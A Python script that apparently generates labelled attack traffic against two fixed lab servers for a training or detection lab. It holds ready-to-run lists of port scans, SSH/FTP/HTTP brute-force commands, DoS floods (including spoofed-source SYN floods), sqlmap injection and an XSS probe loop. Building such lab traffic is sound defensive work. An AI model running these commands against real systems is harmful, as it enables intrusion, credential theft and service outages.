"""Attacks the two servers of the training lab, one family of attacks for each container.

The tools and their settings are different from those in the lab that you start with
start-lab.cmd, so that one stays a fair test. The addresses are fixed: this can only
attack the two servers next to it.
"""

import json
import os
import random
import subprocess
import sys
import time

from people import go_far_away

MINUTES = 25
A, B = "10.30.0.10", "10.30.0.11"
WORDS = "/usr/share/dirb/wordlists/common.txt"
SCANS = [
    "nmap -n -sS --top-ports 100 {t}",
    "nmap -n -sS -T3 {t}",
    "nmap -n -sT -p 1-3000 {t}",
    "nmap -n -sV --top-ports 40 {t}",
    "nmap -n -sF -p 1-400 {t}",
    "nmap -n -sN -p 1-400 {t}",
    "nmap -n -sX -p 1-400 {t}",
    "nmap -n -sA -p 1-400 {t}",
    "nmap -n -sU --top-ports 40 {t}",
    "nmap -n -T2 -p 1-120 {t}",
    "nmap -n -sS -p 22,80,443,3389,445 10.30.0.0/24",
    "nmap -n -sT -p 80 10.30.0.0/24",
    "masscan --rate 1500 -p 1-6000 {t} --wait 1",
    "nc -n -z -w 1 {t} 1-800",
    "nmap -n -sS --scan-delay 300ms --top-ports 150 {t}",
    "nmap -n -A --top-ports 20 {t}",
    "nmap -n -sS --max-rate 5 -p 1-300 {t}",
]
GUESSES = [
    "hydra -I -t 1 -l admin -P /tmp/words ssh://{t}",
    "hydra -I -t 8 -l root -P /tmp/words ssh://{t}",
    "hydra -I -t 16 -l deploy -P /tmp/words ssh://{t}",
    "hydra -I -t 2 -L /tmp/names -p Winter2026 ssh://{t}",
    "medusa -h {t} -u admin -P /tmp/words -M ssh -t 1",
    "medusa -h {t} -u backup -P /tmp/words -M ssh -t 4",
    "nmap -n -p 22 --script ssh-brute --script-args userdb=/tmp/names,passdb=/tmp/words {t}",
    "nmap -n -p 22 --script ssh-brute --script-args userdb=/tmp/names,passdb=/tmp/words,brute.start=1,brute.threads=1 {t}",
    "sh -c 'for word in $(head -40 /tmp/words); do sshpass -p $word ssh -o StrictHostKeyChecking=no admin@{t} true; sleep 3; done'",
    "hydra -I -t 4 -l backup -P /tmp/words ftp://" + B,
    "hydra -I -t 16 -l admin -P /tmp/words ftp://" + B,
    "medusa -h " + B + " -u admin -P /tmp/words -M ftp -t 2",
    "nmap -n -p 21 --script ftp-brute --script-args userdb=/tmp/names,passdb=/tmp/words " + B,
    "hydra -I -t 4 -l admin -P /tmp/words http-get://" + B + "/private/",
    "hydra -I -t 16 -l admin -P /tmp/words http-get://" + B + "/private/",
    "medusa -h " + B + " -u admin -P /tmp/words -M http -m DIR:/private/ -t 3",
]
FLOODS = [
    "wrk -t 1 -c 200 -d 12 -H 'Connection: close' http://{t}/p/3.html",
    "wrk -t 1 -c 400 -d 10 http://{t}/api/3",
    "siege -q -b -c 80 -t 12S http://{t}/p/5.html",
    "siege -q -c 200 -d 1 -t 20S http://{t}/a/7",
    "ab -q -t 12 -c 150 http://{t}/a/9",
    "ab -q -k -t 12 -c 60 http://{t}/p/2.html",
    "ab -q -t 12 -c 40 https://{t}/p/2.html",
    "slowhttptest -B -c 600 -r 100 -i 8 -l 70 -u http://{t}/login",
    "slowhttptest -X -c 500 -r 100 -l 50 -w 1 -y 10 -n 5 -z 5 -u http://{t}/big/1",
    "slowhttptest -H -c 300 -r 50 -i 14 -l 80 -u http://{t}/",
    "slowloris -s 400 --sleeptime 12 {t}",
    "hping3 -q -S -p 80 -i u400 {t}",
    "hping3 -q -S -p 443 -i u400 --rand-source {t}",
    "hping3 -q --udp -p 53 -d 200 -i u400 {t}",
    "hping3 -q -A -p 80 -i u500 {t}",
]
PROBES = [
    "nikto -h http://{t} -maxtime 50s -ask no",
    "dirb http://{t} " + WORDS + " -S -r",
    "ffuf -s -t 5 -w " + WORDS + " -u http://{t}/FUZZ",
    "ffuf -s -t 40 -w " + WORDS + " -u http://{t}/FUZZ",
    "ffuf -s -t 10 -w " + WORDS + " -u https://{t}/FUZZ",
    "sqlmap --batch --flush-session --level 2 -u 'http://{t}/login?id=1'",
    "sqlmap --batch --flush-session --threads 4 --level 3 --risk 2 -u 'http://{t}/login?id=1&name=x'",
    "hydra -I -t 4 -l admin -P /tmp/words " + A + " http-post-form '/login:user=^USER^&password=^PASS^:wrong'",
    "hydra -I -t 16 -l admin -P /tmp/words " + A + " http-post-form '/login:user=^USER^&password=^PASS^:wrong'",
    "sh -c 'for word in $(cat /tmp/words); do curl -s -o /dev/null -d \"user=admin&password=$word\" http://{t}/login; done'",
    "sh -c 'for i in $(seq 60); do curl -s -o /dev/null \"http://{t}/p/1.html?q=<script>alert($i)</script>\"; sleep 0.7; done'",
]
FAMILIES = {"scan": (SCANS, 60, 25), "guessing": (GUESSES, 75, 10), "dos": (FLOODS, 25, 35), "web": (PROBES, 45, 15)}


def main():
    family = sys.argv[1]
    attacks, longest, pause = FAMILIES[family]
    random.seed(family + os.environ.get("FAR", ""))
    words = [
        f"{word}{number}"
        for word in ("summer", "winter", "admin", "password", "delhi", "welcome", "qwerty")
        for number in range(40)
    ]
    open("/tmp/words", "w").write("\n".join(random.sample(words, 220)))
    open("/tmp/names", "w").write("\n".join(f"user{number}" for number in range(120)))
    time.sleep(30)
    until, turn = time.time() + 60 * (MINUTES - 2), []
    while time.time() < until:
        turn = turn or random.sample(attacks, len(attacks))
        command = turn.pop().replace("{t}", random.choice((A, B)))
        seconds = longest if not command.startswith(("slowhttptest", "slowloris")) else 80
        if os.environ.get("FAR"):
            go_far_away(random.random() < 0.75)
        begin = time.time()
        subprocess.run(
            ["timeout", "-k", "3", str(seconds), "sh", "-c", command],
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            check=False,
        )
        with open("/log/attacks.jsonl", "a") as log:
            log.write(json.dumps({"family": family, "command": command, "begin": begin, "end": time.time()}) + "\n")
        time.sleep(random.uniform(0.3, 1.7) * pause)


main()
